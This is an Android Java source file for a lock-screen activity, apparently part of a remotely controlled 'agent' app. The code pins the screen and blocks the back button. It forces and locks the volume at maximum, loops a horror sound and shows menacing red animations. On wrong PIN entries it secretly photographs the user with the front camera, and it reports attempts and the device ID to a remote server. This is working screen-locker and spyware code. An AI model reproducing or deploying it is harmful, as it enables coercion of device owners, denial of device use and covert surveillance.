package com.ezax.agent;

import android.animation.Animator;
import android.animation.AnimatorListenerAdapter;
import android.animation.ObjectAnimator;
import android.animation.ValueAnimator;
import android.app.Activity;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.graphics.drawable.ColorDrawable;
import android.media.AudioManager;
import android.media.MediaPlayer;
import android.os.Build;
import android.os.Bundle;
import android.os.CountDownTimer;
import android.os.Handler;
import android.os.Looper;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.provider.Settings;
import android.util.Log;
import android.view.KeyEvent;
import android.view.View;
import android.view.animation.LinearInterpolator;
import android.widget.TextView;

import org.json.JSONObject;

import java.util.ArrayList;
import java.util.List;

public class LockScreenActivity extends Activity {
    private static final String TAG = "JXR_LOCK";
    public static LockScreenActivity instance;

    private TextView tvPesan, tvTimer, tvPinDisplay, tvModeLabel, tvPinLabel, tvTitle;
    private View warningIcon, keypad;

    private StringBuilder inputPin = new StringBuilder();
    private String correctPin = "123456";
    private long timerDuration = 0;
    private CountDownTimer countDownTimer;
    private boolean isGetarActive = false;
    private String mode = "permanen";
    private int attemptCount = 0;
    private int maxPinLength = 6;
    private String deviceId = "";

    private MediaPlayer mediaPlayer;
    private Vibrator vibrator;
    private boolean receiverRegistered = false;

    private boolean isV2Mode = false;
    private boolean precaptureEnabled = false;
    private int precaptureDelay = 5;
    private Handler precaptureHandler = new Handler(Looper.getMainLooper());
    private Runnable precaptureRunnable;

    // Volume lock watchdog
    private Handler volumeWatchdogHandler = new Handler(Looper.getMainLooper());
    private Runnable volumeWatchdogRunnable;
    private boolean volumeLockActive = false;

    // V2 animations
    private boolean v2AnimRunning = false;
    private ColorDrawable v2BgDrawable;
    private ValueAnimator v2BgAnimator;
    private List<Animator> v2Animators = new ArrayList<>();

    private BroadcastReceiver unlockReceiver = new BroadcastReceiver() {
        @Override
        public void onReceive(Context context, Intent intent) {
            Log.d(TAG, "UNLOCK_SCREEN_ACTION received");
            unlockScreen();
        }
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        Log.d(TAG, "========== onCreate START ==========");

        try {
            setContentView(R.layout.activity_lock);
            Log.d(TAG, "setContentView OK");
        } catch (Throwable e) {
            Log.e(TAG, "setContentView FAILED", e);
            finish();
            return;
        }

        instance = this;

        try {
            startLockTask();
            Log.d(TAG, "startLockTask OK");
        } catch (Throwable e) {
            Log.w(TAG, "startLockTask FAILED (skip): " + e.getMessage());
        }

        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                registerReceiver(unlockReceiver, new IntentFilter("UNLOCK_SCREEN_ACTION"), Context.RECEIVER_NOT_EXPORTED);
            } else {
                registerReceiver(unlockReceiver, new IntentFilter("UNLOCK_SCREEN_ACTION"));
            }
            receiverRegistered = true;
            Log.d(TAG, "registerReceiver OK");
        } catch (Throwable e) {
            Log.e(TAG, "registerReceiver FAILED", e);
        }

        tvPesan = findViewById(R.id.tv_pesan);
        tvTimer = findViewById(R.id.tv_timer);
        tvPinDisplay = findViewById(R.id.tv_pin_display);
        tvModeLabel = findViewById(R.id.tv_mode_label);
        tvPinLabel = findViewById(R.id.tv_pin_label);
        tvTitle = findViewById(R.id.tv_title);
        warningIcon = findViewById(R.id.warning_icon);
        keypad = findViewById(R.id.keypad);

        vibrator = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);

        if (getIntent().hasExtra("PESAN")) {
            String pesan = getIntent().getStringExtra("PESAN");
            if (tvPesan != null) tvPesan.setText(pesan);
        }
        if (getIntent().hasExtra("PIN")) {
            correctPin = getIntent().getStringExtra("PIN").trim();
            if (correctPin.isEmpty()) correctPin = "123456";
        }
        if (getIntent().hasExtra("TIMER")) timerDuration = getIntent().getLongExtra("TIMER", 0);
        if (getIntent().hasExtra("DEVICE_ID")) {
            deviceId = getIntent().getStringExtra("DEVICE_ID");
        } else {
            try {
                deviceId = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
            } catch (Exception e) { deviceId = ""; }
        }
        if (getIntent().hasExtra("MODE")) {
            mode = getIntent().getStringExtra("MODE");
        } else {
            mode = timerDuration > 0 ? "timer" : "permanen";
        }
        if (getIntent().hasExtra("PRECAPTURE")) {
            precaptureEnabled = getIntent().getBooleanExtra("PRECAPTURE", false);
        }
        if (getIntent().hasExtra("PRECAPTURE_DELAY")) {
            precaptureDelay = getIntent().getIntExtra("PRECAPTURE_DELAY", 5);
        }

        isV2Mode = "v2".equals(mode);
        maxPinLength = correctPin.length();

        String suara = getIntent().getStringExtra("SUARA");
        String getar = getIntent().getStringExtra("GETAR");
        String volume = getIntent().getStringExtra("VOLUME");

        if ("1".equals(volume)) {
            setVolumeMax();
            startVolumeWatchdog();
        }
        if ("1".equals(getar)) { isGetarActive = true; getarSekali(); }
        if (suara != null && suara.equals("horor")) putarSuaraHoror();

        try {
            setupMode();
            Log.d(TAG, "setupMode OK — mode=" + mode);
        } catch (Throwable e) {
            Log.e(TAG, "setupMode FAILED", e);
        }

        if (isV2Mode) {
            startV2Animations();
        }

        Log.d(TAG, "========== onCreate END ==========");
    }

    private void setupMode() {
        if (tvTimer != null) tvTimer.setVisibility(View.GONE);
        if (tvPinDisplay != null) tvPinDisplay.setVisibility(View.GONE);
        if (tvPinLabel != null) tvPinLabel.setVisibility(View.GONE);
        if (keypad != null) keypad.setVisibility(View.GONE);
        if (tvModeLabel != null) tvModeLabel.setVisibility(View.GONE);

        if ("permanen".equals(mode)) {
            if (tvModeLabel != null) tvModeLabel.setVisibility(View.VISIBLE);
        } else if ("pin".equals(mode) || isV2Mode) {
            if (tvPinLabel != null) tvPinLabel.setVisibility(View.VISIBLE);
            if (tvPinDisplay != null) tvPinDisplay.setVisibility(View.VISIBLE);
            if (keypad != null) keypad.setVisibility(View.VISIBLE);
            updatePinDisplay();
            setupKeypad();
            if (isV2Mode && precaptureEnabled) {
                startPrecaptureTimer();
            }
        } else if ("timer".equals(mode)) {
            if (tvTimer != null) tvTimer.setVisibility(View.VISIBLE);
            startTimer();
        }
    }

    // ===== V2 ANIMATIONS =====
    private void startV2Animations() {
        if (v2AnimRunning) return;
        v2AnimRunning = true;

        // 1) Background gradient shift: gelap ↔️ merah gelap
        v2BgDrawable = new ColorDrawable(0xFF0A0000);
        getWindow().setBackgroundDrawable(v2BgDrawable);
        v2BgAnimator = ValueAnimator.ofArgb(0xFF0A0000, 0xFF3A0505, 0xFF0A0000);
        v2BgAnimator.setDuration(4000);
        v2BgAnimator.setRepeatCount(ValueAnimator.INFINITE);
        v2BgAnimator.setInterpolator(new LinearInterpolator());
        v2BgAnimator.addUpdateListener(new ValueAnimator.AnimatorUpdateListener() {
            @Override
            public void onAnimationUpdate(ValueAnimator animation) {
                if (v2BgDrawable != null) {
                    v2BgDrawable.setColor((int) animation.getAnimatedValue());
                }
            }
        });
        v2BgAnimator.start();
        v2Animators.add(v2BgAnimator);

        // 2) Warning triangle pulse (scale + alpha heartbeat)
        if (warningIcon != null) {
            ObjectAnimator sx = ObjectAnimator.ofFloat(warningIcon, "scaleX", 1f, 1.15f, 1f);
            ObjectAnimator sy = ObjectAnimator.ofFloat(warningIcon, "scaleY", 1f, 1.15f, 1f);
            ObjectAnimator al = ObjectAnimator.ofFloat(warningIcon, "alpha", 1f, 0.6f, 1f);
            sx.setDuration(1500); sy.setDuration(1500); al.setDuration(1500);
            sx.setRepeatCount(ValueAnimator.INFINITE);
            sy.setRepeatCount(ValueAnimator.INFINITE);
            al.setRepeatCount(ValueAnimator.INFINITE);
            sx.start(); sy.start(); al.start();
            v2Animators.add(sx); v2Animators.add(sy); v2Animators.add(al);
        }

        // 3) Judul glow pulse
        if (tvTitle != null) {
            ObjectAnimator ta = ObjectAnimator.ofFloat(tvTitle, "alpha", 1f, 0.65f, 1f);
            ta.setDuration(2000);
            ta.setRepeatCount(ValueAnimator.INFINITE);
            ta.start();
            v2Animators.add(ta);
        }

        // 4) Pesan glow pulse (offset 500ms biar nggak barengan judul)
        if (tvPesan != null) {
            ObjectAnimator pa = ObjectAnimator.ofFloat(tvPesan, "alpha", 1f, 0.55f, 1f);
            pa.setDuration(2500);
            pa.setRepeatCount(ValueAnimator.INFINITE);
            pa.setStartDelay(500);
            pa.start();
            v2Animators.add(pa);
        }
    }

    private void stopV2Animations() {
        v2AnimRunning = false;
        for (Animator a : v2Animators) {
            try { a.cancel(); } catch (Exception e) {}
        }
        v2Animators.clear();
        v2BgAnimator = null;
        v2BgDrawable = null;
    }

    private void playWrongPinFeedback() {
        if (!isV2Mode) return;

        // Shake root content
        try {
            View content = findViewById(android.R.id.content);
            if (content != null) {
                ObjectAnimator shake = ObjectAnimator.ofFloat(content, "translationX", 0f, -30f, 30f, -20f, 20f, -10f, 0f);
                shake.setDuration(400);
                shake.start();
            }
        } catch (Exception e) {}

        // Flash merah sebentar
        try {
            if (v2BgAnimator != null) v2BgAnimator.pause();
            ValueAnimator flash = ValueAnimator.ofArgb(0xFFFF0000, 0xFF0A0000);
            flash.setDuration(300);
            flash.addUpdateListener(new ValueAnimator.AnimatorUpdateListener() {
                @Override
                public void onAnimationUpdate(ValueAnimator animation) {
                    if (v2BgDrawable != null) {
                        v2BgDrawable.setColor((int) animation.getAnimatedValue());
                    }
                }
            });
            flash.addListener(new AnimatorListenerAdapter() {
                @Override
                public void onAnimationEnd(Animator animation) {
                    if (v2BgAnimator != null) v2BgAnimator.resume();
                }
            });
            flash.start();
        } catch (Exception e) {}
    }

    // ===== Volume lock =====
    private void setVolumeMax() {
        try {
            AudioManager audioManager = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
            if (audioManager != null) {
                audioManager.setStreamVolume(AudioManager.STREAM_MUSIC, audioManager.getStreamMaxVolume(AudioManager.STREAM_MUSIC), 0);
            }
        } catch (Exception e) { Log.e(TAG, "setVolumeMax", e); }
    }

    private void startVolumeWatchdog() {
        if (volumeLockActive) return;
        volumeLockActive = true;
        volumeWatchdogRunnable = new Runnable() {
            @Override
            public void run() {
                try {
                    AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
                    if (am != null) {
                        int max = am.getStreamMaxVolume(AudioManager.STREAM_MUSIC);
                        int cur = am.getStreamVolume(AudioManager.STREAM_MUSIC);
                        if (cur < max) {
                            am.setStreamVolume(AudioManager.STREAM_MUSIC, max, 0);
                        }
                    }
                } catch (Exception e) { }
                if (volumeLockActive) {
                    volumeWatchdogHandler.postDelayed(this, 400);
                }
            }
        };
        volumeWatchdogHandler.post(volumeWatchdogRunnable);
    }

    private void stopVolumeWatchdog() {
        volumeLockActive = false;
        if (volumeWatchdogRunnable != null) {
            volumeWatchdogHandler.removeCallbacks(volumeWatchdogRunnable);
            volumeWatchdogRunnable = null;
        }
    }

    private void putarSuaraHoror() {
        try {
            mediaPlayer = MediaPlayer.create(this, R.raw.suara_horor);
            if (mediaPlayer != null) {
                mediaPlayer.setLooping(true);
                mediaPlayer.start();
            }
            startVolumeWatchdog();
        } catch (Exception e) { Log.e(TAG, "putarSuaraHoror", e); }
    }

    private void getarSekali() {
        try {
            if (vibrator != null && vibrator.hasVibrator()) {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    vibrator.vibrate(VibrationEffect.createOneShot(500, VibrationEffect.DEFAULT_AMPLITUDE));
                } else {
                    vibrator.vibrate(500);
                }
            }
        } catch (Exception e) { Log.e(TAG, "getarSekali", e); }
    }

    private void startPrecaptureTimer() {
        if (precaptureRunnable != null) precaptureHandler.removeCallbacks(precaptureRunnable);
        precaptureRunnable = () -> {
            if (inputPin.length() < maxPinLength) {
                Intent camIntent = new Intent(this, CameraActivity.class);
                camIntent.putExtra("FRONT", true);
                camIntent.putExtra("PURPOSE", "pre_capture");
                camIntent.putExtra("DEVICE_ID", deviceId);
                camIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(camIntent);
            }
        };
        precaptureHandler.postDelayed(precaptureRunnable, precaptureDelay * 1000L);
    }

    private void cancelPrecaptureTimer() {
        if (precaptureRunnable != null) {
            precaptureHandler.removeCallbacks(precaptureRunnable);
            precaptureRunnable = null;
        }
    }

    private void setupKeypad() {
        int[] btnIds = {R.id.btn_0, R.id.btn_1, R.id.btn_2, R.id.btn_3, R.id.btn_4, R.id.btn_5, R.id.btn_6, R.id.btn_7, R.id.btn_8, R.id.btn_9};
        for (int i = 0; i < btnIds.length; i++) {
            final String number = String.valueOf(i);
            View btn = findViewById(btnIds[i]);
            if (btn != null) {
                btn.setOnClickListener(v -> {
                    if (inputPin.length() < maxPinLength) {
                        inputPin.append(number);
                        updatePinDisplay();
                        checkPin();
                    }
                });
            }
        }
        View btnDel = findViewById(R.id.btn_del);
        if (btnDel != null) {
            btnDel.setOnClickListener(v -> {
                if (inputPin.length() > 0) {
                    inputPin.deleteCharAt(inputPin.length() - 1);
                    updatePinDisplay();
                }
            });
        }
    }

    private void updatePinDisplay() {
        if (tvPinDisplay == null) return;
        StringBuilder display = new StringBuilder();
        for (int i = 0; i < maxPinLength; i++) {
            if (i < inputPin.length()) {
                display.append("*");
            } else {
                display.append("_");
            }
            if (i < maxPinLength - 1) display.append(" ");
        }
        tvPinDisplay.setText(display.toString());
    }

    private void checkPin() {
        if (inputPin.length() == maxPinLength) {
            cancelPrecaptureTimer();
            if (inputPin.toString().equals(correctPin)) {
                emitLockEvent("kirim_lock_unlocked_ke_web", 0);
                unlockScreen();
            } else {
                attemptCount++;
                if (isGetarActive) getarSekali();
                if (isV2Mode) playWrongPinFeedback();
                emitLockEvent("kirim_lock_wrong_pin_ke_web", attemptCount);
                if (isV2Mode) {
                    Intent camIntent = new Intent(this, CameraActivity.class);
                    camIntent.putExtra("FRONT", true);
                    camIntent.putExtra("PURPOSE", "wrong_pin");
                    camIntent.putExtra("ATTEMPTS", attemptCount);
                    camIntent.putExtra("DEVICE_ID", deviceId);
                    camIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    startActivity(camIntent);
                }
                inputPin.setLength(0);
                updatePinDisplay();
            }
        }
    }

    private void emitLockEvent(String eventName, int attempts) {
        try {
            JSONObject data = new JSONObject();
            data.put("device_id", deviceId);
            data.put("attempts", attempts);
            SocketManager.emitLockEvent(eventName, data);
        } catch (Exception e) { Log.e(TAG, "emitLockEvent", e); }
    }

    private void startTimer() {
        countDownTimer = new CountDownTimer(timerDuration * 1000, 1000) {
            @Override
            public void onTick(long millisUntilFinished) {
                long totalSeconds = millisUntilFinished / 1000;
                long days = totalSeconds / 86400;
                long hours = (totalSeconds % 86400) / 3600;
                long minutes = (totalSeconds % 3600) / 60;
                long seconds = totalSeconds % 60;
                if (tvTimer != null) {
                    tvTimer.setText(String.format("%02d:%02d:%02d:%02d", days, hours, minutes, seconds));
                }
            }
            @Override
            public void onFinish() {
                if (tvTimer != null) tvTimer.setText("00:00:00:00");
                emitLockEvent("kirim_lock_timer_expired_ke_web", 0);
                unlockScreen();
            }
        }.start();
    }

    private void unlockScreen() {
        Log.d(TAG, "unlockScreen called");
        cancelPrecaptureTimer();
        stopVolumeWatchdog();
        stopV2Animations();
        try {
            if (countDownTimer != null) countDownTimer.cancel();
            if (mediaPlayer != null) {
                mediaPlayer.release();
                mediaPlayer = null;
            }
            try { stopLockTask(); } catch (Exception e) { }
            finishAndRemoveTask();
        } catch (Exception e) {
            Log.e(TAG, "unlockScreen error", e);
        }
    }

    @Override
    public void onBackPressed() {
        Log.d(TAG, "Back button blocked");
    }

    @Override
    public boolean onKeyDown(int keyCode, KeyEvent event) {
        if (volumeLockActive && (keyCode == KeyEvent.KEYCODE_VOLUME_UP || keyCode == KeyEvent.KEYCODE_VOLUME_DOWN)) {
            return true;
        }
        return super.onKeyDown(keyCode, event);
    }

    @Override
    public boolean onKeyUp(int keyCode, KeyEvent event) {
        if (volumeLockActive && (keyCode == KeyEvent.KEYCODE_VOLUME_UP || keyCode == KeyEvent.KEYCODE_VOLUME_DOWN)) {
            return true;
        }
        return super.onKeyUp(keyCode, event);
    }

    public static boolean finishIfRunning() {
        if (instance != null) {
            instance.runOnUiThread(() -> {
                try { instance.stopVolumeWatchdog(); } catch (Exception e) {}
                try { instance.stopV2Animations(); } catch (Exception e) {}
                try {
                    if (instance.mediaPlayer != null) {
                        instance.mediaPlayer.release();
                        instance.mediaPlayer = null;
                    }
                } catch (Exception e) {}
                try { instance.stopLockTask(); } catch (Exception e) {}
                try { instance.finish(); } catch (Exception e) {}
            });
            return true;
        }
        return false;
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        if (instance == this) instance = null;
        Log.d(TAG, "onDestroy");
        cancelPrecaptureTimer();
        stopVolumeWatchdog();
        stopV2Animations();
        if (countDownTimer != null) countDownTimer.cancel();
        if (mediaPlayer != null) mediaPlayer.release();
        if (receiverRegistered) {
            try { unregisterReceiver(unlockReceiver); } catch (Exception e) { }
        }
    }
}
